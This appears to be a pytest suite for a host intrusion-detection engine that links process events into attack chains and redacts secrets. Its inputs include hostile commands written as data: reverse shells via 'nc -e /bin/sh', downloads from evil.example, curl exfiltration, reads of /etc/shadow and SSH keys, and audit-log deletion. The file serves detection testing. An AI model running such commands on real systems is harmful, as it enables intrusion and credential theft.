"""Attack chains: lineage, correlation, counterfactual cuts, redaction."""

import os
import sys
import time

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.dirname(__file__))

from chain_helpers import Host, quiet_intrusion
from chains import ChainEngine
from chains.graph import Shared
from chains.redact import MASK, redact_args
from chains.signals import WEAK_CAP, program_name, tag_event
from node_scoring import score_event


def new_host(**kwargs):
    engine = ChainEngine(**kwargs)
    return engine, Host(engine)


def techniques(command: list[str]) -> set[str]:
    return {s.technique for s in tag_event({"args": command, "comm": command[0]})}


def node(chain, name):
    return next(n for n in chain.graph["nodes"] if n["name"] == name)


# --- the reason this exists ----------------------------------------------------


def test_finds_an_intrusion_in_which_no_single_command_alerts():
    engine, host = new_host()
    quiet_intrusion(host)

    assert not any(score_event(e)["is_threat"] for _, e in host.events)
    (chain,) = engine.chains()
    assert chain.origin == "emergent"
    assert chain.first_alert_at is None
    assert {"discovery", "credential-access", "exfiltration"} <= set(chain.tactics)


def test_same_commands_from_unrelated_trees_do_not_form_a_chain():
    """Causality is the evidence. Without it these are nine coincidences."""
    engine = ChainEngine()
    source = Host()
    quiet_intrusion(source)
    for i, (event_id, event) in enumerate(source.events):
        engine.ingest(event_id, {**event, "ppid": 9000 + i, "ses": 100 + i})
    assert engine.chains() == []


def test_same_commands_spread_over_days_do_not_form_a_chain():
    engine, host = new_host()
    host.run(100, 50, "bash")
    for i, cmd in enumerate(
        [
            "whoami",
            "cat /home/dev/.ssh/id_rsa",
            "tar czf /tmp/b.tgz /etc",
            "curl -T /tmp/b.tgz https://x",
        ]
    ):
        host.run(101 + i, 100, cmd, after=6 * 3600)
    assert engine.chains() == []


def test_admin_running_many_discovery_commands_is_not_an_attack():
    engine, host = new_host()
    host.run(100, 50, "bash")
    for i, cmd in enumerate(
        [
            "whoami",
            "id",
            "uname -a",
            "ps aux",
            "ss -tlnp",
            "ip addr",
            "cat /etc/passwd",
            "hostname",
        ]
        * 5
    ):
        host.run(200 + i, 100, cmd)
    assert engine.chains() == []


def test_alert_opens_a_chain_and_carries_the_steps_before_it():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "curl -o /tmp/x https://evil.example/x")
    host.run(102, 100, "chmod +x /tmp/x")
    (chain,) = engine.chains()
    assert chain.origin == "alert"
    assert [s.proc.name for s in chain.steps] == ["curl", "chmod"]
    assert chain.first_seen < chain.detected_at == chain.first_alert_at


def test_package_install_is_routine_but_not_a_blanket_pardon():
    def install(host, path, uid=1000):
        host.run(100, 50, f"{path} --configure nginx", uid=uid)
        host.run(101, 100, "sh /var/lib/dpkg/info/nginx.postinst configure")
        for i, cmd in enumerate(
            [
                "useradd --system www",
                "id www",
                "rm -f /var/log/nginx/old",
                "systemctl enable nginx",
            ]
        ):
            host.run(110 + i, 101, cmd)

    engine, host = new_host()
    install(host, "/usr/bin/dpkg", uid=0)
    assert engine.chains() == []
    host.run(120, 101, "nc -e /bin/sh 10.0.0.9 1")  # still an alert under dpkg
    assert len(engine.chains()) == 1

    engine, host = new_host()
    install(host, "/usr/bin/dpkg")  # any user can run it with a hook
    assert len(engine.chains()) == 1

    engine, host = new_host()
    install(host, "/tmp/dpkg", uid=0)  # the name alone earns nothing
    assert len(engine.chains()) == 1

    engine, host = new_host()
    host.run(100, 50, ["/bin/bash", "/srv/dpkg"], comm="dpkg", exe="/usr/bin/bash")
    for i, cmd in enumerate(["useradd x", "id", "rm -f /var/log/auth.log", "ss -t"]):
        host.run(110 + i, 100, cmd)
    assert len(engine.chains()) == 1  # nor does a script with that name


# --- lineage --------------------------------------------------------------------


def test_unreported_fork_is_shown_as_a_ghost_with_an_inferred_link():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(301, 300, "nc -e /bin/sh 10.0.0.9 4444")  # pid 300 never exec'd
    (chain,) = engine.chains()
    ghost = next(n for n in chain.graph["nodes"] if n["pid"] == 300)
    assert ghost["ghost"] and ghost["inferred"]
    assert ghost["parent"] == node(chain, "bash")["id"]
    assert not node(chain, "nc")["inferred"]


def test_daemons_without_a_session_are_never_joined_by_inference():
    engine, host = new_host()
    host.run(100, 50, "nc -l 1", ses=None)
    host.run(200, 60, "nc -l 2", ses=None)
    assert len(engine.chains()) == 2


def test_reused_pid_is_a_new_process():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(500, 100, "ls")
    host.run(500, 77, "nc -l 1", ses=9, after=60)
    (chain,) = engine.chains()
    assert "bash" not in {n["name"] for n in chain.graph["nodes"]}


def test_exec_chain_stays_one_process():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "sudo nc -l 1")
    host.run(101, 100, "nc -l 1", after=0.01)
    (chain,) = engine.chains()
    assert len(node(chain, "nc")["commands"]) == 2


def test_service_manager_does_not_join_its_children():
    engine, host = new_host()
    host.run(10, 1, "/usr/lib/systemd/systemd --user", ses=None)
    host.run(100, 10, "nc -l 1", ses=None)
    host.run(200, 10, "nc -l 2", ses=None)
    assert len(engine.chains()) == 2


@pytest.mark.parametrize("name", ["tmux", "systemd", "tini", "sshd"])
def test_a_script_cannot_pose_as_a_service_manager(name):
    engine, host = new_host()
    host.run(100, 50, ["/bin/sh", f"/home/dev/{name}"], comm=name, exe="/usr/bin/dash")
    for i, cmd in enumerate(
        [
            "whoami",
            "cat /home/dev/.ssh/id_rsa",
            "tar czf /srv/b.tgz /home",
            "curl -T /srv/b.tgz https://x",
        ]
    ):
        host.run(101 + i, 100, cmd)
    assert len(engine.chains()) == 1


def test_file_written_in_one_tree_and_run_in_another_is_one_chain():
    engine, host = new_host()
    host.run(100, 50, "bash", ses=7)
    host.run(101, 100, "curl -o /opt/up https://evil.example/up", ses=7)
    host.run(900, 800, "/opt/up", ses=12, after=300)
    host.run(901, 900, "nc -e /bin/sh 10.0.0.9 4444", ses=12)
    (chain,) = engine.chains()
    (edge,) = chain.graph["artifacts"]
    assert edge["path"] == "/opt/up"
    assert {"curl", "up", "nc"} <= {n["name"] for n in chain.graph["nodes"]}


def test_relative_download_path_resolves_against_cwd():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "wget https://evil.example/kit", cwd="/srv")
    host.run(900, 800, "/srv/kit", ses=12)
    host.run(901, 900, "nc -l 1", ses=12)
    assert engine.chains()[0].graph["artifacts"][0]["path"] == "/srv/kit"


def test_reading_the_same_file_does_not_join_trees():
    engine, host = new_host()
    host.run(100, 50, "cat /etc/shadow", ses=1)
    host.run(200, 60, "cat /etc/shadow", ses=2)
    assert len(engine.chains()) == 2


def test_events_without_lineage_fields_still_work():
    """An older sensor omits ppid, ses and cwd."""
    engine, host = new_host()
    event_id = host.run(100, 50, "nc -l 1")
    old = {
        k: v
        for k, v in host.events[0][1].items()
        if k not in ("ppid", "ses", "cwd", "success")
    }
    engine = ChainEngine()
    engine.ingest(event_id, old)
    assert len(engine.chains()) == 1


def test_script_is_named_after_itself_as_auditd_reports_it():
    """For "#!" scripts auditd gives the interpreter as exe and argv[0]."""
    event = {
        "comm": "adduser",
        "exe": "/usr/bin/perl",
        "args": ["/usr/bin/perl", "/usr/sbin/adduser", "--system", "x"],
    }
    assert [s.name for s in tag_event(event)] == ["Local account created"]


def test_dropped_script_is_linked_to_its_download():
    engine, host = new_host()
    host.run(100, 50, "curl -o /opt/up https://evil.example/up")
    host.run(900, 800, ["/bin/sh", "/opt/up"], ses=12, comm="up", exe="/usr/bin/dash")
    host.run(901, 900, "nc -l 1", ses=12)
    assert engine.chains()[0].graph["artifacts"][0]["path"] == "/opt/up"


@pytest.mark.parametrize("disguise", ["ls", "curlx", "/usr/bin/curl-config"])
def test_renaming_argv0_does_not_hide_the_program(disguise):
    event = {"comm": "curl", "args": [disguise, "-T", "/tmp/a", "https://x"]}
    assert {s.technique for s in tag_event(event)} == {"T1048"}


def test_argv0_completes_a_truncated_name():
    event = {"comm": "containerd-shim", "args": ["/usr/bin/containerd-shim-runc-v2"]}
    assert program_name(event) == "containerd-shim-runc-v2"


def test_failed_exec_is_ignored():
    engine, host = new_host()
    host.run(100, 50, "nc -l 1", success=False)
    assert engine.chains() == [] and len(engine.graph) == 0


# --- counterfactual cuts --------------------------------------------------------


def test_cut_never_claims_steps_that_preceded_detection():
    engine, host = new_host()
    quiet_intrusion(host)
    (chain,) = engine.chains()
    bash = chain.graph["cuts"][node(chain, "bash")["id"]]
    after = [s for s in chain.steps if s.ts > chain.detected_at]
    assert 0 < len(after) < len(chain.steps)
    assert bash["prevented"] == len(after)
    by_id = {n["id"]: n for n in chain.graph["nodes"]}
    assert {by_id[i]["name"] for i in bash["blocks"]} == {s.proc.name for s in after}
    assert chain.graph["best_cut"] == node(chain, "bash")["id"]


def test_cut_prefers_the_branch_that_spares_unrelated_work():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(110, 100, "python3 /tmp/run.py")
    host.run(111, 110, "nc -l 1")  # detection
    for i in range(20):
        host.run(400 + i, 100, "make all")
    host.run(112, 110, "cat /etc/shadow")
    (chain,) = engine.chains()
    cuts = chain.graph["cuts"]
    assert chain.graph["best_cut"] == node(chain, "python")["id"]
    assert cuts[node(chain, "python")["id"]]["collateral"] == 0
    assert cuts[node(chain, "bash")["id"]]["collateral"] == 20


def test_file_written_before_the_cut_can_still_run():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "curl -o /opt/up https://evil.example/up")
    host.run(102, 100, "nc -l 1")  # detection
    host.run(900, 800, "/opt/up", ses=12)
    host.run(901, 900, "nc -l 2", ses=12)
    (chain,) = engine.chains()
    assert chain.graph["cuts"][node(chain, "bash")["id"]]["prevented"] == 0
    assert chain.graph["best_cut"] is None


def test_file_written_after_the_cut_never_exists():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(102, 100, "nc -l 1")  # detection
    host.run(103, 100, "curl -o /opt/up https://evil.example/up")
    host.run(900, 800, "/opt/up", ses=12)
    host.run(901, 900, "nc -l 2", ses=12)
    (chain,) = engine.chains()
    assert chain.graph["cuts"][node(chain, "bash")["id"]]["remaining"] == 0


def test_no_cut_is_offered_when_nothing_followed_detection():
    engine, host = new_host()
    host.run(100, 50, "nc -l 1")
    assert engine.chains()[0].graph["best_cut"] is None


# --- determinism, identity, cost --------------------------------------------------


def test_result_is_a_pure_function_of_the_stream():
    source = Host()
    quiet_intrusion(source)
    one, many = ChainEngine(), ChainEngine()
    for event_id, event in source.events:
        one.ingest(event_id, event)
        many.ingest(event_id, event)
        many.chains()  # evaluating often must not change the outcome
    assert one.chains()[0].graph == many.chains()[0].graph
    assert one.chains()[0].chain_id == many.chains()[0].chain_id


def test_chain_keeps_its_id_as_it_grows():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "nc -l 1")
    before = engine.chains()[0].chain_id
    host.run(102, 100, "cat /etc/shadow")
    assert [c.chain_id for c in engine.chains()] == [before]


def test_flood_stays_bounded_and_fast():
    engine, host = new_host(max_processes=5_000)
    host.run(100, 50, "bash")
    started = time.monotonic()
    for i in range(20_000):
        host.run(1000 + i, 100, "whoami", after=0.01)
    host.run(99, 100, "nc -l 1")
    (chain,) = engine.chains()
    assert len(engine.graph) <= 5_001
    assert len(chain.graph["nodes"]) <= 300 and chain.graph["truncated"]
    assert time.monotonic() - started < 20


@pytest.mark.parametrize(
    "unit",
    ["-p ", "--password ", "mysql -p", "curl -u ", "a:", "| ", "> ", "-perm ",
     "/.ssh/id_", ".x", "-d @", "token", "http://", " ", "i", "-", "/etc/cron"],
)  # fmt: skip
def test_hostile_argument_cannot_stall_the_worker(unit):
    payload = (unit * 130_000)[:130_000]  # about the kernel's limit per argument
    engine, host = new_host()
    started = time.monotonic()
    for i, argv0 in enumerate(["sh", "curl", "find", "grep", "tar", "mysql"]):
        host.run(100 + i, 50, [argv0, "-c", payload])
    host.run(200, 50, ["nc", payload])
    engine.chains()
    assert time.monotonic() - started < 2


def test_many_large_commands_are_scanned_once():
    engine, host = new_host()
    host.run(100, 50, "bash")
    for i in range(300):
        host.run(101 + i, 100, ["nc", *["x" * 2000] * 40])
    engine.chains()
    started = time.monotonic()
    engine.chains()
    assert time.monotonic() - started < 0.5


def test_named_output_files_cannot_exhaust_memory():
    engine, host = new_host()
    for i in range(50):
        host.run(100 + i, 50, ["tee", *[f"/srv/{i}/{n}" for n in range(20_000)]])
    assert len(engine.graph._writers) <= 50 * 32


def test_one_process_cannot_grow_a_chain_without_limit():
    engine, host = new_host()
    for _ in range(2000):
        host.run(100, 50, "nc -l 1", after=0.01)
    host.run(100, 50, "cat /etc/shadow")  # new behaviour is still recorded
    (chain,) = engine.chains()
    assert len(chain.steps) <= 60
    assert "T1003.008" in chain.techniques
    assert len(chain.graph["nodes"][-1]["commands"]) <= 10


# --- signals and redaction ----------------------------------------------------------


@pytest.mark.parametrize(
    "command, expected",
    [
        (["curl", "-T", "/tmp/a", "https://x"], "T1048"),
        (["curl", "-F", "f=@/etc/hosts", "https://x"], "T1048"),
        (["wget", "-O", "/tmp/x", "http://x/y"], "T1105"),
        (["find", "/", "-perm", "-4000"], "T1083"),
        (["sh", "-c", "echo '* * * * * /x' > /etc/cron.d/x"], "T1053.003"),
        (["tee", "-a", "/root/.ssh/authorized_keys"], "T1098.004"),
        (["python3.12", "-c", "import socket,subprocess"], "T1059.006"),
        (["base64", "/home/a/.aws/credentials"], "T1552.004"),
        (["rm", "-rf", "/var/log/audit"], "T1070.002"),
    ],
)
def test_technique_is_recognised(command, expected):
    assert expected in techniques(command)


@pytest.mark.parametrize(
    "command",
    [
        ["curl", "https://api.example/health"],
        ["cat", "/home/a/.ssh/id_rsa.pub"],
        ["ssh", "-i", "/home/a/.ssh/id_rsa", "host"],
        ["tar", "xzf", "release.tgz"],
        ["crontab", "-l"],
        ["cat", "/etc/cron.d/backup"],
        ["bash", "-c", "cat /etc/cron.d/backup > /home/a/copy"],
        ["systemctl", "restart", "nginx"],
        ["git", "commit", "-m", "remove token from config"],
    ],
)
def test_ordinary_command_carries_no_signal(command):
    assert techniques(command) == set()


def test_a_partly_hidden_command_line_is_itself_a_signal():
    event = {"comm": "scp", "args": ["scp", "x", "u@h:/y"], "args_partial": True}
    assert {s.technique for s in tag_event(event)} == {"T1048", "T1027"}


def test_weak_signals_stay_below_the_alert_threshold():
    source = Host()
    quiet_intrusion(source)
    weights = [s.weight for _, e in source.events for s in tag_event(e)]
    assert weights and max(weights) <= WEAK_CAP


_PW = "hunter2"
_LOGIN = "app:" + _PW  # built here so secret scanners do not flag this file
_CURL = ["curl", "-u"]


@pytest.mark.parametrize(
    "args, secret",
    [
        (["mysql", "--password", "hunter2"], "hunter2"),
        (["app", "--db-password=hunter2"], "hunter2"),
        (["app", "--db-password=correct hunter2 'x"], "hunter2"),
        (["app", "--password", "-hunter2"], "hunter2"),
        (["curl", "-H", "Authorization: Custom a hunter2"], "hunter2"),
        (["curl", "-H", "Authorization: Bearer abcdef123456"], "abcdef123456"),
        (["psql", "postgres://app:hunter2@db/x"], "hunter2"),
        (["env", "AWS_SECRET_ACCESS_KEY=abc/def"], "abc/def"),
        (["sh", "-c", "API_KEY=zzz ./run"], "zzz"),
        (["sh", "-c", "app --password hunter2 --verbose"], "hunter2"),
        (["sshpass", "-p", "hunter2", "ssh", "h"], "hunter2"),
        (["sh", "-c", 'password="hunter2" ./run'], "hunter2"),
        (
            ["app", "--json", '{"password": "hunter2"}'],
            "hunter2",
        ),
        (["sshpass", "-phunter2", "ssh", "h"], "hunter2"),
        (["mysql", "-uroot", "-phunter2"], "hunter2"),
        ([*_CURL, _LOGIN, "https://x"], "hunter2"),
        (["curl", f"--user={_LOGIN}", "https://x"], "hunter2"),
        (["bash", "-c", " ".join(["curl -s -u", _LOGIN, "https://x"])], "hunter2"),
        (["bash", "-c", "mysqldump -h db -phunter2 app"], "hunter2"),
    ],
)
def test_secrets_are_masked(args, secret):
    masked = redact_args(args)
    assert secret not in " ".join(masked) and MASK in " ".join(masked)


@pytest.mark.parametrize(
    "args",
    [
        ["tar", "czf", "/var/tmp/b.tgz", "/home/dev"],
        ["curl", "-T", "/tmp/a", "https://x:8443/u"],
        ["ssh", "-p", "2222", "host"],
        ["sh", "-c", "mkdir -p /srv/app && curl -s https://x"],
    ],
)
def test_ordinary_arguments_are_left_alone(args):
    assert redact_args(args) == args


def _ids(chain):
    return {node["pid"]: node["id"] for node in chain.graph["nodes"]}


def test_a_flood_cannot_hide_what_raised_an_alert():
    """The process must be on the page, or nobody can freeze it from there."""
    engine, host = new_host()
    host.run(100, 50, "bash")
    for i in range(400):
        host.run(1000 + i, 100, "whoami", after=0.01)
    host.run(90, 100, "bash")
    host.run(91, 90, "nc -l 1")
    (chain,) = engine.chains()
    assert chain.graph["truncated"] and len(chain.graph["nodes"]) == 300
    ids = _ids(chain)
    assert {91, 90, 100} <= ids.keys()  # and how it came about
    alert = next(n for n in chain.graph["nodes"] if n["pid"] == 91)
    assert alert["parent"] == ids[90]


def test_nesting_one_alert_deeply_does_not_crowd_out_another():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "bash")
    host.run(102, 101, "nc -l 1")
    for i in range(400):
        host.run(1000 + i, 999 + i if i else 100, "bash", after=0.01)
    host.run(2000, 1399, "nc -l 2")
    (chain,) = engine.chains()
    assert {102, 101, 2000, 1399} <= _ids(chain).keys()


def test_an_id_always_means_the_same_process():
    engine, host = new_host()
    host.run(100, 50, "bash")
    host.run(101, 100, "nc -l 1")
    before = _ids(engine.chains()[0])
    for i in range(400):
        host.run(1000 + i, 100, "whoami", after=0.01)
    after = _ids(engine.chains()[0])
    kept = before.keys() & after.keys()
    assert 101 in kept
    assert all(before[pid] == after[pid] for pid in kept)
    assert len(set(after.values())) == len(after)


# --- cost over a long run ------------------------------------------------------


def test_what_has_not_changed_for_a_while_is_not_worked_out_again(monkeypatch):
    now, evaluated = [0.0], []
    engine, host = new_host(clock=lambda: now[0])
    evaluate = ChainEngine._evaluate
    monkeypatch.setattr(
        ChainEngine,
        "_evaluate",
        lambda self, steps, files: evaluated.append(len(steps))
        or evaluate(self, steps, files),
    )
    quiet_intrusion(host)
    (first,) = engine.chains()
    now[0] = 299.0  # a parent may still turn up
    engine.chains()
    assert len(evaluated) == 2
    now[0] = 301.0
    assert engine.chains() == [first]
    assert len(evaluated) == 2

    quiet_intrusion(host)  # it goes on
    (grown,) = engine.chains()
    assert grown.chain_id == first.chain_id
    assert len(grown.steps) > len(first.steps) and len(evaluated) == 3


def test_what_is_the_same_is_kept_once_and_masked_every_time():
    shared = Shared(most=20)
    secret = ["curl", "-u", "ann:hunter2", "https://x"]
    first, again = shared.argv(secret), shared.argv(list(secret))
    assert first is again and "hunter2" not in " ".join(first)
    for i in range(100):  # start over some times
        shared.argv(["ls", f"/srv/{i}"])
    assert shared.argv(secret) == first
    assert len(shared._known) <= 20 and len(shared._safe) <= 2
